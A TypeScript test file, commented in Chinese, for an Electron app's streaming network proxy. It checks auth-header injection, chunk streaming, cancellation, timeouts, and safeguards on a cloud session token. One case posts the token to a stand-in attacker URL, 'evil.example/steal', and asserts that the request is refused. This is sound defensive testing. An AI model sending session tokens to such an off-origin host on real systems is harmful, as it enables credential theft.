/**
 * 主进程流式代理闸（3.8.0 · Phase S1-3；3.9.1 补 cloud:token 三条安全闸）
 *
 * 验四件事：① 按 secretRef 注入鉴权头（密钥不出现在 URL/渲染层）；② 分块下推；
 *          ③ 取消会 abort 上游；④ 未登记的引用如实报错（不静默无鉴权发出）。
 *
 * 3.9.1 追加（投稿广场 SSE 复用这条通道带来的越权面，必须钉住）：
 *   ⑤ `cloud:token` 能取到云会话令牌，且**渲染层自设的 Authorization 被覆盖**；
 *   ⑥ 目标是别的 origin 时**一律拒绝且不发出请求**（否则渲染层能把令牌送到第三方）；
 *   ⑦ 除 `cloud:token` 之外的任何 `cloud:*` 引用一律拒绝；
 *   ⑧ 未登录云端（没有登录服务器 origin）时拒绝，不退回"无鉴权发送"。
 */
import { createRequire } from 'node:module'

const require = createRequire(import.meta.url)
const { createNetProxy } = require('../electron/netProxy.cjs') as {
  createNetProxy: (deps: {
    ipcMain: unknown
    session: unknown
    getVault: () => { get(ref: string): Promise<string> }
    /** 3.9.1：云会话令牌（只有 `cloud:token` 取得到） */
    getCloudToken?: () => string
    /** 3.9.1：登录服务器 origin（来源白名单） */
    getAuthOrigin?: () => string
  }) => void
}

let pass = 0, fail = 0
function ok(name: string, cond: boolean, extra = '') {
  if (cond) { pass++; console.log(`PASS ${name}`) }
  else { fail++; console.log(`FAIL ${name}${extra ? ' :: ' + extra : ''}`) }
}

type Handler = (...args: unknown[]) => unknown
function makeIpc() {
  const handlers = new Map<string, Handler>()
  return {
    handlers,
    ipcMain: {
      handle: (ch: string, fn: Handler) => handlers.set(ch, fn),
      on: () => undefined,
    },
  }
}

function makeEvent() {
  const events: Array<Record<string, unknown>> = []
  return {
    events,
    event: {
      sender: {
        id: 1,
        isDestroyed: () => false,
        send: (ch: string, payload: Record<string, unknown>) => events.push({ ch, ...payload }),
      },
    },
  }
}

async function waitEnd(events: Array<Record<string, unknown>>) {
  for (let i = 0; i < 200; i++) {
    if (events.some(e => e.type === 'end' || e.type === 'error')) return
    await new Promise(r => setTimeout(r, 5))
  }
  throw new Error('等待流结束超时')
}

{
  const { ipcMain, handlers } = makeIpc()
  const seen: Array<{ url: string; headers: Record<string, string> }> = []
  const session = {
    defaultSession: {
      fetch: async (url: string, init: { headers: Record<string, string> }) => {
        seen.push({ url, headers: init.headers })
        const body = new ReadableStream<Uint8Array>({
          start(c) { c.enqueue(new TextEncoder().encode('da')); c.enqueue(new TextEncoder().encode('ta: [DONE]')); c.close() },
        })
        return new Response(body, { status: 200, headers: { 'content-type': 'text/event-stream' } })
      },
    },
  }
  createNetProxy({ ipcMain, session, getVault: () => ({ get: async (ref: string) => { if (ref === 'vault:ai:p1') return 'sk-secret-xyz'; throw new Error('没有这条凭证') } }) })
  const start = handlers.get('net:stream:start')!
  const { event, events } = makeEvent()
  const meta = await start(event, {
    id: 'stream-abcdefgh', url: 'https://api.example.com/v1/chat', method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-yfe-vault-ref': 'spoof' },
    body: '{}', secretRef: 'vault:ai:p1', auth: 'bearer',
  }) as { ok: boolean; status: number }
  ok('① 启动成功并返回状态', meta.ok && meta.status === 200)
  ok('① 鉴权头由主进程注入（Bearer）', seen[0]?.headers.Authorization === 'Bearer sk-secret-xyz')
  ok('① 侧信道头被剥掉', !('x-yfe-vault-ref' in (seen[0]?.headers || {})))
  ok('① 密钥没有进 URL', !seen[0]?.url.includes('sk-secret-xyz'))
  await waitEnd(events)
  const text = events.filter(e => e.type === 'chunk').map(e => new TextDecoder().decode(e.chunk as Uint8Array)).join('')
  ok('② 分块按序下推', text === 'data: [DONE]')

  const miss = await start({ sender: { id: 1, isDestroyed: () => false, send: () => undefined } }, {
    id: 'stream-missing', url: 'https://api.example.com', secretRef: 'vault:ai:none',
  }) as { ok: boolean; error?: string }
  ok('④ 引用不存在 ⇒ 明确失败（不无鉴权发出）', !miss.ok && /凭证/.test(String(miss.error)))
}

{
  // 取消：上游流不结束，cancel 后应 abort
  const { ipcMain, handlers } = makeIpc()
  let aborted = false
  const session = {
    defaultSession: {
      fetch: async (_url: string, init: { signal: AbortSignal }) => {
        const body = new ReadableStream<Uint8Array>({
          start(c) {
            init.signal.addEventListener('abort', () => { aborted = true; c.error(new Error('aborted')) }, { once: true })
          },
        })
        return new Response(body, { status: 200 })
      },
    },
  }
  createNetProxy({ ipcMain, session, getVault: () => ({ get: async () => 'k' }) })
  const start = handlers.get('net:stream:start')!
  const cancel = handlers.get('net:stream:cancel')!
  const { event } = makeEvent()
  await start(event, { id: 'stream-cancel1', url: 'https://x.example', secretRef: 'vault:search' })
  await cancel(event, 'stream-cancel1')
  await new Promise(r => setTimeout(r, 30))
  ok('③ 取消会 abort 上游请求', aborted)
}

{
  // 慢流长输出：收到响应头后应清除建连超时，后续 chunk 晚于 timeoutMs 到达也不得误杀
  const { ipcMain, handlers } = makeIpc()
  const session = {
    defaultSession: {
      fetch: async () => {
        const body = new ReadableStream<Uint8Array>({
          start(c) {
            c.enqueue(new TextEncoder().encode('first-'))
            setTimeout(() => {
              c.enqueue(new TextEncoder().encode('late-chunk'))
              c.close()
            }, 90)
          },
        })
        return new Response(body, { status: 200 })
      },
    },
  }
  createNetProxy({ ipcMain, session, getVault: () => ({ get: async () => 'k' }) })
  const start = handlers.get('net:stream:start')!
  const { event, events } = makeEvent()
  const meta = await start(event, { id: 'stream-slow-sse', url: 'https://api.example.com/chat', timeoutMs: 40 }) as { ok: boolean }
  await waitEnd(events)
  const txt = events.filter(e => e.type === 'chunk').map(e => new TextDecoder().decode(e.chunk as Uint8Array)).join('')
  const hasErr = events.some(e => e.type === 'error')
  ok('⑤ 响应头到达后清建连超时，慢输出不被 timeoutMs 截断', meta.ok && !hasErr && txt === 'first-late-chunk')
}

{
  // 建连卡死（迟迟不回响应头）：必须在 timeoutMs 时中止并报错误
  const { ipcMain, handlers } = makeIpc()
  const session = {
    defaultSession: {
      fetch: (_url: string, init: { signal: AbortSignal }) => new Promise((_res, rej) => {
        init.signal.addEventListener('abort', () => rej(new Error('header timeout')), { once: true })
      }),
    },
  }
  createNetProxy({ ipcMain, session, getVault: () => ({ get: async () => 'k' }) })
  const start = handlers.get('net:stream:start')!
  const { event } = makeEvent()
  const res = await start(event, { id: 'stream-hang-hdr', url: 'https://api.example.com/hang', timeoutMs: 35 }) as { ok: boolean }
  ok('⑤ 响应头超时未返回仍在 timeoutMs 时失败', !res.ok)
}

/**
 * 3.9.1 · `cloud:token` 的三条安全闸 + 一个"未登录"分支。
 * 这一段是本次改动**最该被钉住**的地方：投稿广场 SSE 复用 3.8.0 的流式通道，
 * 顺手就可能把「渲染层能指定任意 URL」与「能注入云会话令牌」两件事叠成一个越权面。
 */
{
  const { ipcMain, handlers } = makeIpc()
  const seen: Array<{ url: string; headers: Record<string, string> }> = []
  let fetched = 0
  const session = {
    defaultSession: {
      fetch: async (url: string, init: { headers: Record<string, string> }) => {
        fetched += 1
        seen.push({ url, headers: init.headers })
        const body = new ReadableStream<Uint8Array>({ start(c) { c.close() } })
        return new Response(body, { status: 200, headers: { 'content-type': 'text/event-stream' } })
      },
    },
  }
  createNetProxy({
    ipcMain,
    session,
    getVault: () => ({ get: async () => 'sk-from-vault' }),
    getCloudToken: () => 'session-token-abc',
    getAuthOrigin: () => 'https://youth-fantasy-engine.online',
  })
  const start = handlers.get('net:stream:start')!
  const { event } = makeEvent()

  const good = await start(event, {
    id: 'stream-cloud-ok',
    url: 'https://youth-fantasy-engine.online/api/community/stream',
    headers: { Accept: 'text/event-stream', Authorization: 'Bearer spoofed-by-renderer' },
    secretRef: 'cloud:token',
  }) as { ok: boolean }
  const authKeys = Object.keys(seen[0]?.headers || {}).filter(k => k.toLowerCase() === 'authorization')
  ok('⑤ cloud:token 命中云会话令牌', good.ok && seen[0]?.headers.Authorization === 'Bearer session-token-abc')
  ok('⑤ 渲染层自设 Authorization 被覆盖（不是两个头并存）',
    authKeys.length === 1 && seen[0]?.headers[authKeys[0]] === 'Bearer session-token-abc')
  ok('⑤ 令牌没有进 URL', !String(seen[0]?.url || '').includes('session-token-abc'))

  const beforeOffOrigin = fetched
  const offOrigin = await start(event, {
    id: 'stream-cloud-evil', url: 'https://evil.example/steal', secretRef: 'cloud:token',
  }) as { ok: boolean; error?: string }
  ok('⑥ 目标 origin 与登录服务器不一致 ⇒ 拒绝', !offOrigin.ok && /登录服务器/.test(String(offOrigin.error)))
  ok('⑥ 拒绝时**一个字节都没发出去**', fetched === beforeOffOrigin)

  const otherRef = await start(event, {
    id: 'stream-cloud-other', url: 'https://youth-fantasy-engine.online/api/community/stream', secretRef: 'cloud:vault',
  }) as { ok: boolean }
  ok('⑦ 除 cloud:token 外的 cloud:* 引用一律拒绝', !otherRef.ok && fetched === beforeOffOrigin)
}

{
  // 未登录云端：没有登录服务器 origin —— 必须拒绝，且不能退回"无鉴权发送"
  const { ipcMain, handlers } = makeIpc()
  let fetched = 0
  const session = {
    defaultSession: {
      fetch: async () => { fetched += 1; return new Response(new ReadableStream({ start(c) { c.close() } }), { status: 200 }) },
    },
  }
  createNetProxy({
    ipcMain, session,
    getVault: () => ({ get: async () => 'k' }),
    getCloudToken: () => '',
    getAuthOrigin: () => '',
  })
  const start = handlers.get('net:stream:start')!
  const { event } = makeEvent()
  const r = await start(event, {
    id: 'stream-cloud-anon', url: 'https://youth-fantasy-engine.online/api/community/stream', secretRef: 'cloud:token',
  }) as { ok: boolean; error?: string }
  ok('⑧ 未登录云端 ⇒ 拒绝并如实报错', !r.ok && /登录/.test(String(r.error)) && fetched === 0)
}

console.log(`\n———— netStreamProxy：${pass} 通过 / ${fail} 失败 ————`)
if (fail > 0) process.exit(1)